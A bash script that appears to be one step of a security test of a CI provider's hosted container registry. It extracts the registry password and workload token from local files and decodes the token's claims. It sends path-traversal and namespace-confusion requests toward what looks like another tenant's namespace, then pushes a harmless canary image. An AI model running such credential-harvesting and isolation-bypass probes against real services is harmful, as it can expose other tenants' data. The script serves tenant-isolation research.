#!/usr/bin/env bash
# Lane: internal container registry — A1 PUSH job (org A hosted Default cluster).
# Canary images only. No token values printed.
set +e
say() { echo; echo "### $*"; }
body() { head -c 320 /tmp/r.body 2>/dev/null | tr '\n' ' '; echo; }
req() { # req <label> <curl args...>
  local label="$1"; shift
  local c
  c=$(curl -sS -m 20 -o /tmp/r.body -w '%{http_code}' "$@")
  echo "[$label] code=$c body=$(body)"
}

REG="${BUILDKITE_HOSTED_REGISTRY_URL:-}"; HOST="${REG%%/*}"; NS="${REG#*/}"
TAG="${CANARY_TAG:-zzcanary$(date +%s)}"
ORG="$BUILDKITE_ORGANIZATION_SLUG"; PIPE="$BUILDKITE_PIPELINE_SLUG"; BN="$BUILDKITE_BUILD_NUMBER"
JOB="$BUILDKITE_JOB_ID"

say "CONTEXT org=$ORG pipeline=$PIPE build=$BN job=$JOB"
echo "REG=$REG HOST=$HOST NS=$NS TAG=$TAG"
echo "dns_nscr=$(getent hosts "$HOST" 2>/dev/null | awk '{print $1}' | head -1)"
stat -c 'token_json mode=%a owner=%U size=%s' /var/run/nsc/token.json 2>&1
stat -c 'docker_cfg mode=%a owner=%U size=%s' /tmp/nsc/.docker/config.json 2>&1

say "WORKLOAD TOKEN CLAIMS (no value)"
python3 - <<'PY'
import json, base64, datetime
d = json.load(open('/var/run/nsc/token.json'))
t = d.get('bearer_token', '')
parts = t.split('.')
print('workload_jwt_segments=%d len=%d' % (len(parts), len(t)))
def dec(s):
    s += '=' * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
try:
    c = dec(parts[1])
    keep = {k: c.get(k) for k in ('tenant_id','tenant_visible_name','instance_id','iss','aud','exp')}
    if c.get('exp'):
        keep['exp_utc'] = datetime.datetime.utcfromtimestamp(c['exp']).isoformat() + 'Z'
        keep['ttl_hours_from_now'] = round((c['exp'] - datetime.datetime.utcnow().timestamp()) / 3600.0, 2)
    print(json.dumps(keep, indent=1))
    print('permissions=' + (base64.b64decode(c['permissions']).decode() if c.get('permissions') else 'none')[:600])
except Exception as e:
    print('decode_err', str(e)[:120])
PY

say "DOCKER CONFIG SHAPE (keys and type only)"
python3 - <<'PY'
import json
try:
    d = json.load(open('/tmp/nsc/.docker/config.json'))
    print('top_keys', sorted(d.keys()))
    for host, v in (d.get('auths') or {}).items():
        print('auth_host', host, 'fields', sorted(v.keys()), 'username', v.get('username'))
    print('credsStore', d.get('credsStore'), 'credHelpers', list((d.get('credHelpers') or {}).keys()))
except Exception as e:
    print('cfg_err', str(e)[:120])
PY
PW=$(python3 -c 'import json;print(json.load(open("/tmp/nsc/.docker/config.json"))["auths"]["nscr.io"]["password"])' 2>/dev/null)
if [ -n "$PW" ]; then
  echo "pw_present=yes pw_len=${#PW} pw_sha12=$(printf %s "$PW" | sha256sum | cut -c1-12)"
  echo "pw_is_jwt_segments=$(awk -F. '{print NF}' <<< "$PW")"
fi
T=$(python3 -c 'import json;print(json.load(open("/var/run/nsc/token.json"))["bearer_token"])' 2>/dev/null)
BASIC=$(printf 'token:%s' "$PW" | base64 -w0)

say "AUTH MODEL AT REGISTRY ROOT"
req noauth_v2 "https://$HOST/v2/"
req wrongpw_v2 -u token:definitely-wrong-password "https://$HOST/v2/"
req basic_v2 -H "Authorization: Basic $BASIC" "https://$HOST/v2/"
req bearer_v2 -H "Authorization: Bearer $T" "https://$HOST/v2/"
req basic_catalog -H "Authorization: Basic $BASIC" "https://$HOST/v2/_catalog?n=100"
req basic_ns_catalog -H "Authorization: Basic $BASIC" "https://$HOST/v2/$NS/_catalog?n=100"
req basic_catalog_alt -H "Authorization: Basic $BASIC" "https://$HOST/v2/_catalog"

say "PATH CONFUSION / NAMESPACE GRANULARITY (GET only)"
for p in \
  "/v2/$NS/../r6etjko2a29l8/zz-probe/tags/list" \
  "/v2/$NS/%2e%2e/r6etjko2a29l8/zz-probe/tags/list" \
  "/v2/$NS%2F..%2Fr6etjko2a29l8%2Fzz-probe/tags/list" \
  "/v2/library/zz-probe/tags/list" \
  "/v2/zz-probe/tags/list" \
  "/v2/${NS^^}/zz-probe/tags/list" \
  "/v2/$NS-evil/zz-probe/tags/list" \
  "/v2/$NS/zz-probe/../../_catalog" ; do
  c=$(curl -sS -m 15 --path-as-is -o /tmp/r.body -w '%{http_code}' -H "Authorization: Basic $BASIC" "https://$HOST$p")
  echo "[path $p] code=$c body=$(head -c 200 /tmp/r.body | tr '\n' ' ')"
done

say "BUILD + PUSH CANARY to own namespace"
mkdir -p /root/canary/rootfs
printf 'CANARY=ORIGINAL_A1 org=%s pipeline=%s build=%s tag=%s ts=%s\n' "$ORG" "$PIPE" "$BN" "$TAG" "$(date -u +%FT%TZ)" > /root/canary/rootfs/canary.txt
printf '#!/bin/sh\necho CANARY_CMD_EXECUTED_FROM_A1\nexit 0\n' > /root/canary/rootfs/canary-cmd
chmod +x /root/canary/rootfs/canary-cmd
tar -C /root/canary/rootfs -cf /root/canary/rootfs.tar .
docker pull -q busybox:latest >/dev/null 2>&1 && BUSYBOX_OK=1 || BUSYBOX_OK=0
echo "busybox_pull_ok=$BUSYBOX_OK"
if [ "$BUSYBOX_OK" = "1" ]; then
  cat /root/canary/rootfs.tar | docker import --change 'CMD ["sh","-c","cat /canary.txt; /canary-cmd"]' - zz-canary:local >/dev/null 2>&1
else
  cat /root/canary/rootfs.tar | docker import --change 'CMD ["/canary-cmd"]' - zz-canary:local >/dev/null 2>&1
fi
docker tag zz-canary:local "$REG/zz-canary:$TAG"
printf '%s' "$PW" | docker login "$HOST" -u token --password-stdin >/tmp/login.out 2>&1
echo "docker_login_rc=$? login_out=$(tr '\n' ' ' </tmp/login.out | head -c 160)"
docker push "$REG/zz-canary:$TAG" >/tmp/push.out 2>&1
echo "docker_push_rc=$? push_tail=$(tail -c 400 /tmp/push.out | tr '\n' ' ')"
echo "local_digest=$(docker inspect --format '{{index .RepoDigests 0}}' "$REG/zz-canary:$TAG" 2>/dev/null)"

say "OWN-NAMESPACE READS AFTER PUSH"
req own_tags -H "Authorization: Basic $BASIC" "https://$HOST/v2/$NS/zz-canary/tags/list"
req own_manifest -H "Authorization: Basic $BASIC" -H 'Accept: application/vnd.oci.image.manifest.v1+json' "https://$HOST/v2/$NS/zz-canary/manifests/$TAG"
curl -sS -m 20 -o /dev/null -D /tmp/mhdr -H "Authorization: Basic $BASIC" -H 'Accept: application/vnd.oci.image.manifest.v1+json' "https://$HOST/v2/$NS/zz-canary/manifests/$TAG"
echo "manifest_headers: $(grep -i -E 'docker-content-digest|content-type|www-authenticate' /tmp/mhdr | tr '\n' ' ')"

say "NSC REGISTRY CLI SURFACE (help only)"
timeout 15 nsc --help 2>&1 | grep -i -E 'registry|container|image' | head -10
timeout 15 nsc registry --help 2>&1 | head -20

say "A1 RESULT"
echo "A1_CANARY_REF=$REG/zz-canary:$TAG"
echo "A1_TAG=$TAG"
